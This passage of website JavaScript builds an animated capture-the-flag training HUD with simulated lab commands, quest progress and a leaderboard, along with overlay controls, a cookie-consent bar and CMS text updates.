      const tc = getTierSolvedCounts();
      const tt = CTF_TIER_TOTALS;
      const rank = ctfQuestState.rank;
      const labels = [
        `EASY ${tc.easy}/${tt.easy}`,
        `NORM ${tc.normal}/${tt.normal}`,
        `HARD ${tc.hard}/${tt.hard}`,
        `ELITE ${tc.elite}/${tt.elite}`,
        `RANK ${rank}/9`
      ];
      const states = [
        tc.easy >= tt.easy ? 'is-cleared' : 'is-current',
        tc.normal >= tt.normal ? 'is-cleared' : (rank >= 2 ? 'is-current' : ''),
        tc.hard >= tt.hard ? 'is-cleared' : (rank >= 4 ? 'is-current' : ''),
        tc.elite >= tt.elite ? 'is-cleared' : (rank >= 6 ? 'is-current' : ''),
        rank >= 9 ? 'is-cleared' : (rank >= 3 ? 'is-current' : '')
      ];
      ctfSealPills.forEach((pill, idx) => {
        pill.textContent = labels[idx] || '';
        pill.classList.remove('is-current', 'is-cleared');
        if (states[idx]) pill.classList.add(states[idx]);
      });
      if (typeof updateUpperOpsTelemetry === 'function') updateUpperOpsTelemetry();
      if (ctfExplorerPopEl && !ctfExplorerPopEl.classList.contains('is-hidden')) {
        renderCtfExplorerModal();
      }
    }

    function refreshCtfQuestHudPanel() {
      if (!ctfTty1Body) return;
      ctfTty1Body.textContent = '';
      const active = getActiveQuest();
      const tc = getTierSolvedCounts();
      const tt = CTF_TIER_TOTALS;
      appendMiniLine(ctfTty1Body, `fs-os@tty1:~$ quests --status (${ctfQuestState.solvedQuests.length}/${CTF_QUEST_CHAIN.length} • ${ctfQuestState.xp} XP)`, 'cmd');
      appendMiniLine(ctfTty1Body, `[${tc.easy >= tt.easy ? '✓' : '►'}] EASY   (${tc.easy}/${tt.easy}) +100XP [R0 OPEN]`, tc.easy >= tt.easy ? 'ok' : 'warn');
      appendMiniLine(ctfTty1Body, `[${tc.normal >= tt.normal ? '✓' : (ctfQuestState.rank >= 2 ? '►' : '#')}] NORMAL (${tc.normal}/${tt.normal}) +200XP [R2+]`, ctfQuestState.rank >= 2 ? 'sys' : 'dim');
      appendMiniLine(ctfTty1Body, `[${tc.hard >= tt.hard ? '✓' : (ctfQuestState.rank >= 4 ? '►' : '#')}] HARD   (${tc.hard}/${tt.hard}) +350XP [R4+]`, ctfQuestState.rank >= 4 ? 'sys' : 'dim');
      appendMiniLine(ctfTty1Body, `[${tc.elite >= tt.elite ? '✓' : (ctfQuestState.rank >= 6 ? '►' : '#')}] ELITE  (${tc.elite}/${tt.elite}) +500XP [R6+]`, ctfQuestState.rank >= 6 ? 'ok' : 'dim');
      appendMiniLine(ctfTty1Body, `> ACTIVE: ${active ? `${active.id} (${active.title.slice(0, 26)})` : 'ALL DONE'}`, 'ok', true);
      syncCtfMultiHudSeals();
    }

    function pushCtfRadarEvent(rawCmd, outcome) {
      if (!ctfHudStageEl || ctfHudStageEl.classList.contains('is-hidden')) return;
      const safeCmd = String(rawCmd || '').replace(/\s+/g, ' ').slice(0, 34);
      const stamp = new Date().toISOString().slice(11, 19);
      const isAlert = outcome === 'BLOCKED' || outcome === 'FAILED_AUTH' || outcome === 'ADMIN_RESTRICTED_PROBE';
      const isWin = outcome === 'CHALLENGE_SOLVED' || outcome === 'CHALLENGE_STAGE_CLEARED';
      appendMiniLine(
        ctfTty3Body,
        `[${stamp}] ${isWin ? 'SEAL BREACH' : (isAlert ? 'PROBE TRACED' : 'CTF TELEMETRY')} :: "${safeCmd}" -> [${outcome}]`,
        isWin ? 'ok' : (isAlert ? 'crit' : 'warn'),
        true
      );
      syncCtfMultiHudSeals();
    }

    function stopCtfMultiHud() {
      ctfHudTimers.forEach((id) => clearTimeout(id));
      ctfHudTimers = [];
      if (ctfRadarInterval) {
        clearInterval(ctfRadarInterval);
        ctfRadarInterval = null;
      }
      if (ctfDossierInterval) {
        clearInterval(ctfDossierInterval);
        ctfDossierInterval = null;
      }
      ctfMiniTerms.forEach((t) => t.classList.remove('is-popped'));
      ctfHudStageEl.classList.remove('is-active', 'is-mobile-drawer');
    }

    function startCtfMultiHud() {
      stopCtfMultiHud();
      const shouldShow = (!terminalUnlocked && !companionVisible && getTerminalRole() !== 'admin') || (terminalUnlocked && adminArenaMode);
      ctfHudStageEl.classList.toggle('is-hidden', !shouldShow);
      if (!shouldShow) return;

      ctfHudStageEl.classList.add('is-active');
      syncCtfMultiHudSeals();
      hydrateVisitorIpTelemetry();
      syncDockButtonStates();
      if (ctfExplorerPopEl) ctfExplorerPopEl.classList.add('is-hidden');
      if (ctfCodecPopEl) ctfCodecPopEl.classList.add('is-hidden');
      [ctfTty1Body, ctfTty2Body, ctfTty3Body, ctfTty4Body, ctfTty5Body, ctfTty6Body].forEach((b) => { b.textContent = ''; });

      // Staggered 1-by-1 Sci-Fi 6-Panel Multi-HUD Boot Pop-In (CyberDeckOS style!)
      const popDelays = [70, 210, 350, 490, 630, 770];
      ctfMiniTerms.forEach((term, idx) => {
        const tid = setTimeout(() => {
          term.classList.add('is-popped');
        }, popDelays[idx]);
        ctfHudTimers.push(tid);
      });

      // TTY1: Live 200-Quest 4-Tier Real-Time Cybersecurity Training Ladder
      const tcBoot = getTierSolvedCounts();
      const ttBoot = CTF_TIER_TOTALS;
      const curBoot = getActiveQuest();
      const tty1Lines = [
        [`fs-os@tty1:~$ quests --all (${ctfQuestState.solvedQuests.length}/${CTF_QUEST_CHAIN.length} • ${ctfQuestState.xp.toLocaleString()} XP)`, 'cmd'],
        [`[${tcBoot.easy >= ttBoot.easy ? '✓' : '►'}] EASY   (${tcBoot.easy}/${ttBoot.easy}) +100XP [R0 OPEN]`, 'ok'],
        [`[${ctfQuestState.rank >= 2 ? '►' : '#'}] NORMAL (${tcBoot.normal}/${ttBoot.normal}) +200XP [RANK 2+]`, ctfQuestState.rank >= 2 ? 'sys' : 'dim'],
        [`[${ctfQuestState.rank >= 4 ? '►' : '#'}] HARD   (${tcBoot.hard}/${ttBoot.hard}) +350XP [RANK 4+]`, ctfQuestState.rank >= 4 ? 'sys' : 'dim'],
        [`[${ctfQuestState.rank >= 6 ? '►' : '#'}] ELITE  (${tcBoot.elite}/${ttBoot.elite}) +500XP [RANK 6+]`, ctfQuestState.rank >= 6 ? 'warn' : 'dim'],
        [`> ACTIVE: ${curBoot ? `${curBoot.id} — ${curBoot.title.slice(0, 26)}` : 'READY'}`, 'warn']
      ];
      streamMiniTerm(ctfTty1Body, tty1Lines, 140, 65, () => { ctfTty1Body.scrollTop = 0; });

      // TTY2: Interactive 9-Category Cyber-Range Toolkit, Beginner Path, Notes & Codec Lab
      streamMiniTerm(ctfTty2Body, [
        [`fs-os@tty2:~$ arena --9cats // ${CTF_QUEST_CHAIN.length} MISSIONS`, 'cmd'],
        ['  nmap | dirb | curl | ps aux | pcap | dig', 'ok'],
        ['  exiftool | objdump | checksec | apk-inspect', 'sys']
      ], 260, 65, () => {
        const chipRow = SEC.el('div', { className: 'cmd-ctf-chips' }, [
          ['🧭 PATH', 'path', true],
          [`${CTF_QUEST_CHAIN.length} QUESTS`, 'quests', true],
          ['🔍 NMAP', 'nmap 10.10.14.11', true],
          ['⚙ PS AUX', 'ps aux', false],
          ['📡 PCAPS', 'pcap list', false],
          ['🖼 STEGO', 'exiftool list', false],
          ['🔬 CHECKSEC', 'checksec list', false],
          ['🔐 CODEC', 'codec', true],
          ['📝 NOTES', 'notes', false],
          ['⚡ TWIST', 'twist', false],
          ['HOP NEXT', 'hop next', false],
          ['95+ TOOLS', 'tools', false]
        ].map(([lbl, cmdStr, isPrimary]) => SEC.el('button', {
          type: 'button',
          className: `cmd-ctf-chip-btn${isPrimary ? ' cmd-ctf-chip-btn--primary' : ''}`,
          text: lbl,
          onClick: () => runFromHudChip(cmdStr)
        })));
        ctfTty2Body.appendChild(chipRow);
        ctfTty2Body.scrollTop = 0;
      });

      // TTY3: Live Continuous Real-Time Training & Plot Twist SOC Sensor
      streamMiniTerm(ctfTty3Body, [
        ['fs-os@tty3:~$ tail -f /var/log/arena/sensor.log', 'cmd'],
        [`[INIT] FS-OS ARENA armed :: ${CTF_QUEST_CHAIN.length} Missions • 9 Categories • 114 Live Ops`, 'ok'],
        ['[OP]   Live Virtual Linux + Network + Stego + Reversing + Binary + Mobile/HW Lab', 'warn'],
        [`[SEAL] Conquer ${CTF_QUEST_CHAIN.length}/${CTF_QUEST_CHAIN.length} -> Unlock FULL WORLD + Wall of Fame!`, 'sys']
      ], 390, 75);

      const ambientRadarLines = [
        ['[SOC-TWIST] Tip: Run "twist" anytime for a Live Red-Team Plot Twist drill!', 'warn'],
        ['[CODEC] Offline Base64/32/58, XOR, Vigenere, AES-256-GCM ready ("codec")', 'ok'],
        [`[ARENA] ${CTF_QUEST_CHAIN.length} missions + 50 Bug Bounty Triage cases (${CTF_TOTAL_XP_POOL.toLocaleString()} XP)`, 'sys'],
        ['[INTEL] Operation Phantom Meridian monitoring adversary lateral movement...', 'dim'],
        ['[WATCH] Awaiting next defensive command on TTY0 ("hop next" skips solved)...', 'dim']
      ];
      ctfRadarInterval = setInterval(() => {
        if (!overlay.classList.contains('is-open') || ctfHudStageEl.classList.contains('is-hidden') || document.hidden) return;
        const [msg, cls] = ambientRadarLines[ctfRadarTickIdx % ambientRadarLines.length];
        ctfRadarTickIdx += 1;
        appendMiniLine(ctfTty3Body, msg, cls, true);
      }, 3200);

      // TTY4: Interactive Sandbox Evidence Filesystem Lab (14 Clickable Files!)
      streamMiniTerm(ctfTty4Body, [
        ['fs-os@tty4:~$ ls /lab/evidence/ (14 files)', 'cmd'],
        ['> Click any virtual lab artifact to inspect:', 'ok']
      ], 510, 70, () => {
        const probeRow = SEC.el('div', { className: 'cmd-ctf-chips' }, [
          ['briefing.txt', 'cat briefing.txt'],
          ['signal_01.hex', 'cat signal_01.hex'],
          ['waf_alert.log', 'cat waf_alert.log'],
          ['crontab.bak', 'cat crontab.bak'],
          ['lab_vault_env.bak', 'cat lab_vault_env.bak'],
          ['lab_api_swagger.json', 'cat lab_api_swagger.json'],
          ['lab_api_trace.http', 'cat lab_api_trace.http'],
          ['lab_cloud_iam.json', 'cat lab_cloud_iam.json'],
          ['lab_k8s_pod.yaml', 'cat lab_k8s_pod.yaml'],
          ['lab_soc_edr.log', 'cat lab_soc_edr.log']
        ].map(([lbl, cmdStr]) => SEC.el('button', {
          type: 'button',
          className: 'cmd-ctf-chip-btn',
          text: lbl,
          onClick: () => runFromHudChip(cmdStr)
        })));
        ctfTty4Body.appendChild(probeRow);
        ctfTty4Body.scrollTop = 0;
      });

      // TTY5: Live Cycling Active Quest, Cyber-Range & Toolkit Dossier
      const dossierFrames = [
        () => {
          const activeQ = getActiveQuest();
          return [
            ['fs-os@tty5:~$ watch -n 4 arena --active', 'cmd'],
            [`ACTIVE : ${activeQ ? `${activeQ.id} [${activeQ.tierLabel}] +${activeQ.xp}XP` : 'CTF-001'}`, 'ok'],
            [`DOMAIN : ${activeQ?.domain || 'SOC & Crypto'} — ${activeQ?.title?.slice(0, 24) || ''}`, 'sys'],
            [`SCORE  : ${ctfQuestState.solvedQuests.length}/${CTF_QUEST_CHAIN.length} Solved • ${ctfQuestState.xp}/${CTF_TOTAL_XP_POOL} XP`, 'warn'],
            [`CMD    : "quest", "flag <ans>", "hop <1-${CTF_QUEST_CHAIN.length}>", "boxes"`, 'dim']
          ];
        },
        () => [
          ['fs-os@tty5:~$ arena --cyber-range', 'cmd'],
          ['$ boxes                 -> List 5 Virtual Lab Machines', 'ok'],
          ['$ scan lab-vault-01     -> Enumerate ports & leaks', 'sys'],
          ['$ bounties [1-5]        -> 50 Bug-Bounty Triage Cases', 'sys'],
          ['$ twist / sitrep        -> Live Plot Twist Incident Drill', 'warn']
        ],
        () => [
          ['fs-os@tty5:~$ arena --codec-lab', 'cmd'],
          ['$ codec / autodecode    -> Visual Crypto Lab & Auto-Unwrap', 'ok'],
          ['$ b32dec / b58dec / xor -> Multi-base & Repeating-Key XOR', 'sys'],
          ['$ vigenere-dec / hmac   -> Classical Cipher & HMAC-SHA256', 'sys'],
          ['$ aes-enc / aes-dec     -> Real Web Crypto AES-256-GCM', 'warn']
        ]
      ];
      streamMiniTerm(ctfTty5Body, dossierFrames[0](), 630, 75, () => { ctfTty5Body.scrollTop = 0; });
      ctfDossierInterval = setInterval(() => {
        if (!overlay.classList.contains('is-open') || ctfHudStageEl.classList.contains('is-hidden') || document.hidden) return;
        ctfDossierIdx = (ctfDossierIdx + 1) % dossierFrames.length;
        ctfTty5Body.textContent = '';
        dossierFrames[ctfDossierIdx]().forEach(([t, c], i, arr) => appendMiniLine(ctfTty5Body, t, c, i === arr.length - 1));
        ctfTty5Body.scrollTop = 0;
      }, 4500);

      // TTY6: WORLD Teaser & 10-Rank Career Unlock Roadmap
      streamMiniTerm(ctfTty6Body, [
        ['fs-os@tty6:~$ cat /arena/.world_unlock', 'cmd'],
        [`[R0->R2] ALL ${ttBoot.easy}/${ttBoot.easy} EASY   -> NORMAL (${ttBoot.normal}) + lab-api-02`, 'sys'],
        ['[RANK 3] Sector Mirage -> V-Display + WORLD Preview', 'ok'],
        [`[R4->R6] ALL NORMAL/HARD -> ELITE (${ttBoot.elite}) + lab-soc-05`, 'warn'],
        [`[RANK 9] CONQUER ALL ${CTF_QUEST_CHAIN.length}/${CTF_QUEST_CHAIN.length} -> FULL WORLD UNLOCKED!`, 'crit'],
        ['> WORLD: Real Live Cyber Attacks, Attacked Sites, Ransomware & 3D OSINT!', 'ok']
      ], 750, 70, () => { ctfTty6Body.scrollTop = 0; });
    }

    function syncCtfMultiHudVisibility() {
      const shouldShow = (!terminalUnlocked && !companionVisible && getTerminalRole() !== 'admin') || (terminalUnlocked && adminArenaMode);
      ctfHudStageEl.classList.toggle('is-hidden', !shouldShow);
      if (shouldShow && overlay && overlay.classList.contains('is-open')) {
        syncCtfMultiHudSeals();
      } else if (!shouldShow) {
        stopCtfMultiHud();
      }
    }

    const stageWrap = SEC.el('div', { className: 'cmd-deck-stage' }, [topBarEl, leftRailEl, companionWin, ctfHudStageEl, mainWin, floatingKbdEl, bottomDockEl]);

    overlay = SEC.el('div', { id: 'hud-command-modal', className: 'hud-overlay hud-overlay--cmd-drawer' }, [stageWrap, dropZoneEl, snapGuideV, snapGuideH]);
    overlay.addEventListener('click', (e) => {
      if (e.target === overlay) closeOverlay(overlay);
    });
    overlay._printChallenge = () => printSingleQuestBrief(getActiveQuest());
    overlay._playBoot = playBootBanner;
    overlay._printNotice = (msg, kind) => printLine(msg, kind || 'warn');
    overlay._onClose = () => {
      saveVDisplaySessionState(false);
      stopCtfMultiHud();
      stopBootSplashResources();
      finishVirtualOsBoot();
      stopKbdRgbLoop();
      stopDeckCanvasLoop();
      if (vOpenWindows.has('vworld')) closeVirtualWindowById('vworld');
      if (vDisplayFull) setVDisplayFullscreen(false);
      toggleFloatingKeyboard(false);
    };
    overlay._onOpen = (openOpts) => {
      terminalUnlocked = isTerminalAuthorized();
      applyDeckPrefsToDom();
      syncTerminalLockUi();
      const reqTab = (openOpts && openOpts.autoOpenTab) || 'shell';
      const wantAutoAuth = Boolean(openOpts && openOpts.autoAuth);
      if (isLocalHostOrigin() && wantAutoAuth) {
        checkHostVaultSession(false).then((linked) => {
          if (linked) {
            terminalUnlocked = true;
            setTerminalRole('admin');
            syncTerminalLockUi();
            introPlayedThisPage = true;
            setCompanionOpen(true, reqTab);
            if (reqTab === 'files') fetchHostDirectory('');
            printLine('[AUTO-AUTH] Local FS-VAULT Studio session detected — Host Bridge, Real PC Drives & PowerShell UNLOCKED!', 'ok');
          } else {
            if (!terminalUnlocked) {
              terminalUnlocked = true;
              setTerminalRole('admin');
              syncTerminalLockUi();
            }
            hostAuthState.showAuthBox = true;
            introPlayedThisPage = true;
            setCompanionOpen(true, reqTab);
            printLine('[LOCALHOST AUTH] Sign in with your local FS-VAULT Studio Admin email & passphrase below to unlock real PC drives & PowerShell.', 'warn');
          }
        });
        return;
      }
      if (terminalUnlocked) {
        const launchFullDeck = () => {
          if (!companionVisible) setCompanionOpen(true, reqTab);
          else {
            applyDeckLayoutToDom();
            startDeckCanvasLoop();
          }
          checkHostVaultSession(true);
          if (!cachedSatFeed) fetchSatellitesForDeck();
          if (!cachedThreatFeed) fetchThreatsForDeck();
        };
        if (!introPlayedThisPage) {
          introPlayedThisPage = true;
          playCyberdeckIntro(launchFullDeck, true);
        } else {
          launchFullDeck();
        }
      } else if (companionVisible) {
        setCompanionOpen(false);
      }
      if (!terminalUnlocked) {
        startCtfMultiHud();
      } else {
        stopCtfMultiHud();
      }
    };
    document.body.appendChild(overlay);
    applyDeckPrefsToDom();
    renderDeckTabs();
    renderBottomDockCards();

    // Auto-Save V-DISPLAY Workspace on Mobile App Switch, Screen Lock, Tab Hide & Close!
    const flushMobileVState = () => {
      if (vDisplayVisible || vOpenWindows.size > 0) saveVDisplaySessionState(vDisplayVisible);
    };
    document.addEventListener('visibilitychange', () => {
      if (document.visibilityState === 'hidden') flushMobileVState();
    });
    global.addEventListener('pagehide', flushMobileVState);
    global.addEventListener('beforeunload', flushMobileVState);

    // Auto-Restore Saved V-DISPLAY Session on Mobile/Desktop Reopen (Unless Fresh Reboot or ?reset=1!)
    try {
      const urlReset = /[?&]reset=1\b/i.test(global.location.search || '');
      const urlShare = /[?&](shareloc|nav)=1\b/i.test(global.location.search || '');
      const rawSaved = !urlReset && !urlShare && global.localStorage ? global.localStorage.getItem(VDISP_STATE_KEY) : null;
      if (rawSaved) {
        const saved = JSON.parse(rawSaved);
        if (saved && saved.open && (saved.visitorActive || isWorldViewerAuthorized())) {
          vRestoringState = true;
          if (!isWorldViewerAuthorized() && saved.visitorActive) {
            setTerminalRole('user');
          }
          vOsBootPlayed = true;
          openOverlay(overlay);
          syncTerminalLockUi();
          toggleVirtualDisplay(true, Boolean(saved.full || isCompactViewport() || !isVAdmin()), false);
          const appsToRestore = Array.isArray(saved.openApps) ? saved.openApps : [];
          appsToRestore.forEach((item) => {
            if (!item || !item.id) return;
            if (!isVAdmin() && !VISITOR_ALLOWED_VAPPS.has(item.id)) return;
            const w = launchVirtualApp(item.id);
            if (w && w.el) {
              if (item.left) w.el.style.left = item.left;
              if (item.top) w.el.style.top = item.top;
              if (item.width) w.el.style.width = item.width;
              if (item.height) w.el.style.height = item.height;
              if (item.maximized) { w.maximized = true; w.el.classList.add('is-maximized'); }
              if (item.minimized) { w.minimized = true; w.el.classList.add('is-minimized'); }
            }
          });
          renderVTaskbarPills();
          vRestoringState = false;
          saveVDisplaySessionState(true);
        }
      }
    } catch (_e) {
      vRestoringState = false;
    }
    // Dynamic Re-Layout on Mobile Portrait <-> Landscape Rotation & Mobile WebView Resize
    let _vRotTimer = null;
    const handleVDisplayViewportChange = () => {
      syncUniversalViewport();
      if (!vDisplayVisible) return;
      if (_vRotTimer) clearTimeout(_vRotTimer);
      _vRotTimer = setTimeout(() => {
        const compactNow = isCompactViewport();
        if (compactNow && !vDisplayFull) {
          setVDisplayFullscreen(true);
        }
        vOpenWindows.forEach((winObj) => {
          if (!winObj || !winObj.el) return;
          if (compactNow) {
            winObj.maximized = true;
            winObj.el.classList.add('is-maximized');
          }
        });
        applyVDisplayConfigToDom();
      }, 90);
    };
    global.addEventListener('resize', handleVDisplayViewportChange, { passive: true });
    global.addEventListener('orientationchange', handleVDisplayViewportChange, { passive: true });
    if (global.visualViewport && typeof global.visualViewport.addEventListener === 'function') {
      global.visualViewport.addEventListener('resize', handleVDisplayViewportChange, { passive: true });
    }

    syncTerminalLockUi();
    return overlay;
  }

  function openCommandDeck(opts) {
    const overlay = buildCommandDeck();
    openOverlay(overlay);
    if (typeof overlay._playBoot === 'function') {
      setTimeout(() => overlay._playBoot(), 110);
    }
    if (opts && opts.reason === 'world-gate' && !isWorldViewerAuthorized() && typeof overlay._printNotice === 'function') {
      setTimeout(() => {
        overlay._printNotice('[🌍 WORLD INTEL GATE] WORLD holds Real-Time Global Cyber Attacks, Live Attacked Websites, Ransomware Trackers, Passive OSINT & 3D Earth Telemetry — Type "world-preview" to explore what awaits, reach Rank 3 for Preview, or conquer ALL 150 Big Arena Quests (Rank 9) for FULL UNRESTRICTED WORLD!', 'warn');
        if (typeof overlay._printChallenge === 'function') overlay._printChallenge();
      }, 480);
    }
    if (typeof overlay._onOpen === 'function') overlay._onOpen(opts);
  }

  function openOverlay(overlay) {
    if (!overlay) return;
    playHudSfx('open');
    syncUniversalViewport();
    overlay.classList.add('is-open');
    document.body.classList.add('fs-modal-locked');
    document.body.style.overflow = 'hidden';
    const focusTarget = overlay.querySelector('#hud-cmd-input, .hud-window__close');
    if (focusTarget) {
      setTimeout(() => focusTarget.focus(), 60);
    }
  }

  function closeOverlay(overlay) {
    if (!overlay) return;
    playHudSfx('close');
    overlay.classList.remove('is-open');
    if (typeof overlay._onClose === 'function') overlay._onClose();
    const anyOpen = document.querySelector('.hud-overlay.is-open');
    if (!anyOpen) {
      document.body.classList.remove('fs-modal-locked');
      document.body.style.overflow = '';
    }
  }

  /* ---------- 7. GDPR / CCPA / AdSense Privacy Consent Bar ---------- */
  function initPrivacyConsent() {
    const existing = SEC.readSafePref(SEC.STORAGE_KEYS.consent, SEC.ALLOWED_CONSENT, '');
    if (existing) {
      maybeLoadMonetization(existing);
      return;
    }

    const bar = SEC.el('aside', {
      id: 'hud-consent-bar',
      className: 'hud-consent',
      role: 'dialog',
      'aria-label': 'Privacy and Cookie Preferences'
    }, [
      SEC.el('div', { className: 'hud-consent__text' }, [
        SEC.el('div', { className: 'hud-consent__title', text: 'PRIVACY PROTOCOL // ZERO-TRACKING DEFAULT' }),
        SEC.el('span', {
          text: 'FuturisticSoftwares stores zero credentials or personal profiles. Only essential preferences are saved locally. Optional monetization cookies remain disabled unless accepted. '
        }),
        SEC.el('a', { href: 'privacy-policy.html', text: 'Read Privacy Policy' })
      ]),
      SEC.el('div', { className: 'hud-consent__actions' }, [
        SEC.el('button', {
          type: 'button',
          className: 'hud-btn hud-btn--ghost hud-btn--sm',
          text: 'Essential Only',
          onClick: () => {
            SEC.writeSafePref(SEC.STORAGE_KEYS.consent, 'essential', SEC.ALLOWED_CONSENT);
            bar.setAttribute('hidden', '');
            showToast('Privacy preference saved: Essential Only');
          }
        }),
        SEC.el('button', {
          type: 'button',
          className: 'hud-btn hud-btn--primary hud-btn--sm',
          text: 'Accept All',
          onClick: () => {
            SEC.writeSafePref(SEC.STORAGE_KEYS.consent, 'all', SEC.ALLOWED_CONSENT);
            bar.setAttribute('hidden', '');
            maybeLoadMonetization('all');
            showToast('Privacy preference saved: All Preferences Accepted');
          }
        })
      ])
    ]);

    document.body.appendChild(bar);
  }

  function maybeLoadMonetization(consentLevel) {
    if (!CFG || !CFG.monetization || !CFG.monetization.adsenseEnabled) return;
    if (consentLevel !== 'all') return;
    const pubId = String(CFG.monetization.adsensePublisherId || '').trim();
    const isRealPub = /^ca-pub-\d{16}$/.test(pubId) && pubId !== 'ca-pub-0000000000000000';
    if (isRealPub && !document.getElementById('fs-adsense-loader')) {
      const s = document.createElement('script');
      s.id = 'fs-adsense-loader';
      s.async = true;
      s.crossOrigin = 'anonymous';
      s.src = `https://pagead2.googlesyndication.com/pagead/js/adsbygoogle.js?client=${encodeURIComponent(pubId)}`;
      document.head.appendChild(s);
    }
    document.querySelectorAll('.fs-monetization-slot').forEach((slot) => {
      slot.classList.add('is-active');
    });
  }

  /* ---------- 8. Wire Shell Controls & Keyboard Shortcuts ---------- */
  /* ---------- 7b. Admin-Editable Site Text, Page Headlines & Footer (CMS siteContent) ---------- */
  const PAGE_KEYS = {
    '': 'index',
    'index.html': 'index',
    'gallery.html': 'gallery',
    'store.html': 'store',
    'about.html': 'about',
    'security.html': 'security',
    'contact.html': 'contact',
    'cyberdeckos.html': 'cyberdeckos',
    'privacy-policy.html': 'privacy',
    'terms.html': 'terms'
  };

  function normText(s) {
    return String(s || '').replace(/\s+/g, ' ').trim();
  }

  // Only overwrite when the Admin text actually differs (keeps original rich markup when untouched)
  function setTextIfChanged(node, value) {
    if (!node) return;
    const next = normText(value);
    if (!next) return;
    if (normText(node.textContent) !== next) node.textContent = next;
  }

  function applyHeadline(h1, headline, accent, separator) {
    if (!h1) return;
    const head = normText(headline);
    const acc = normText(accent);
    if (!head && !acc) return;
    const combined = acc ? (head ? `${head}${separator}${acc}` : acc) : head;
    if (normText(h1.textContent) === combined) return;
    h1.textContent = '';
    if (head) h1.appendChild(SEC.el('span', { text: head, dataset: { kinetic: '' } }));
    if (acc) {
      if (head) h1.appendChild(document.createTextNode(separator));
      h1.appendChild(SEC.el('span', { className: 'text-prism', text: acc, dataset: { kinetic: '' } }));
    }
  }

  function applyAdminSiteContent() {
    const liveCms = global.FS_CMS_PUBLISHED || CMS || {};
    const sc = liveCms.siteContent;
    if (!sc || typeof sc !== 'object') return;
    const brand = sc.brand || {};
    const footer = sc.footer || {};

    document.querySelectorAll('.hud-brand__name').forEach((n) => setTextIfChanged(n, brand.name));
    document.querySelectorAll('.hud-brand__sub').forEach((n) => setTextIfChanged(n, brand.subtitle));
    setTextIfChanged(document.querySelector('.hud-pill--shield span:last-child'), brand.shieldLabel);
    setTextIfChanged(document.querySelector('.hud-topbar__group:last-child > span'), brand.nodeTag);

    setTextIfChanged(document.querySelector('.hud-footer__grid > div:first-child > p'), footer.description);
    setTextIfChanged(document.querySelector('.hud-footer__bottom > span:first-child'), footer.copyright);
    setTextIfChanged(document.querySelector('.hud-footer__bottom > span:last-child'), footer.buildTag);

    const file = (global.location.pathname.split('/').pop() || '').toLowerCase();
    const key = PAGE_KEYS[file];
    const page = key && sc.pages ? sc.pages[key] : null;
    if (!page) return;

    if (key === 'index') {
      setTextIfChanged(document.querySelector('.hero-hud__kicker span[data-kinetic]'), page.eyebrow);
      applyHeadline(document.querySelector('.hero-hud__open h1'), page.headline, page.headlineAccent, ' — ');
      setTextIfChanged(document.querySelector('.hero-hud__lead'), page.description);
      setTextIfChanged(document.getElementById('home-cta-heading'), page.ctaHeadline);
      setTextIfChanged(document.getElementById('home-cta-text'), page.ctaText);
    } else {
      setTextIfChanged(document.querySelector('.page-banner .hud-eyebrow'), page.eyebrow);
      applyHeadline(document.querySelector('.page-banner h1'), page.headline, page.headlineAccent, ' ');
      setTextIfChanged(document.querySelector('.page-banner .hud-section-desc'), page.description);
    }
  }

  function bindShellControls() {
    try {
      applyAdminSiteContent();
    } catch (_e) {
      // Never let CMS text hydration break the HUD shell
    }
    applyAdminVisualConfig();
    initLiveThemeSyncListeners();
    bindGlobalCyberAudio();

    document.querySelectorAll('.hud-progress-fill[data-width]').forEach((bar) => {
      const w = Math.max(0, Math.min(100, Number(bar.dataset.width) || 90));
      bar.style.width = `${w}%`;
    });

    document.querySelectorAll('[data-open-command]').forEach((btn) => {
      btn.addEventListener('click', openCommandDeck);
    });

    document.querySelectorAll('[data-open-security]').forEach((btn) => {
      btn.addEventListener('click', openSecurityMonitor);
    });

    document.querySelectorAll('[data-reset-consent]').forEach((btn) => {
      btn.addEventListener('click', () => {
        try {
          global.localStorage.removeItem(SEC.STORAGE_KEYS.consent);
        } catch (_e) {
          // ignore
        }
        const existingBar = document.getElementById('hud-consent-bar');
        if (existingBar) existingBar.remove();
        initPrivacyConsent();
      });
    });

    const menuBtn = document.getElementById('hud-menu-toggle');
    const navEl = document.getElementById('hud-primary-nav');
    if (menuBtn && navEl) {
      menuBtn.addEventListener('click', () => {
        const open = navEl.classList.toggle('is-open');
        menuBtn.setAttribute('aria-expanded', String(open));
        menuBtn.textContent = open ? '×' : '≡';
      });
    }

    global.addEventListener('keydown', (evt) => {
      if ((evt.ctrlKey || evt.metaKey) && evt.key.toLowerCase() === 'k') {
        evt.preventDefault();
        openCommandDeck();
      } else if (evt.key === 'Escape' || evt.key === 'Esc') {
        document.querySelectorAll('.hud-overlay.is-open').forEach((ov) => closeOverlay(ov));
        if (navEl && navEl.classList.contains('is-open')) {
          navEl.classList.remove('is-open');
          if (menuBtn) {
            menuBtn.setAttribute('aria-expanded', 'false');
            menuBtn.textContent = '≡';
          }
        }
      }
    }, true);
  }

  async function hydratePublicWallOfFame() {
    const mounts = [...document.querySelectorAll('[data-wall-of-fame-mount]')];
    if (!mounts.length) return;

    const host = String(global.location.hostname || '').toLowerCase();
    const isDirect = host === '127.0.0.1' || host === 'localhost' || host === '::1' || /\.trycloudflare\.com$/i.test(host);
    let apiUrl = '';
    if (isDirect) {
      apiUrl = '/api/public/ctf-leaderboard';
    } else {
      const pubCfg = global.FS_CMS_PUBLISHED || {};
      const beacon = String((pubCfg.site && pubCfg.site.telemetryCollectorUrl) || pubCfg.publicBeaconUrl || '').trim();
      if (beacon && /^https:\/\/[^/]+/i.test(beacon)) {
        try { apiUrl = `${new URL(beacon).origin}/api/public/ctf-leaderboard`; } catch (_e) { apiUrl = ''; }
      }
    }

    let payload = null;
    if (apiUrl) {
      payload = await fetch(apiUrl, { cache: 'no-store' }).then((r) => (r.ok ? r.json() : null)).catch(() => null);
    }
    if (!payload || (!Array.isArray(payload.entries) && !Array.isArray(payload.wallOfFame))) {
      payload = await fetch('assets/data/wall-of-fame.json', { cache: 'no-store' }).then((r) => (r.ok ? r.json() : null)).catch(() => null);
    }
    const allEntries = Array.isArray(payload && payload.entries) ? payload.entries : [];
    const totalArenaQuests = Number((payload && payload.totalQuests) || 200);
    const totalArenaXp = Number((payload && payload.totalXpPool) || 54500);
    const grandmasters = Array.isArray(payload && payload.wallOfFame) && payload.wallOfFame.length
      ? payload.wallOfFame
      : allEntries.filter((e) => e.pinnedFounder || e.wallOfFameSubmitted || Number(e.solvedCount || 0) >= totalArenaQuests || Number(e.rank || 0) >= 9);

    const fmtPubUtc = (iso) => {
      if (!iso) return '';
      const d = new Date(iso);
      if (Number.isNaN(d.getTime())) return '';
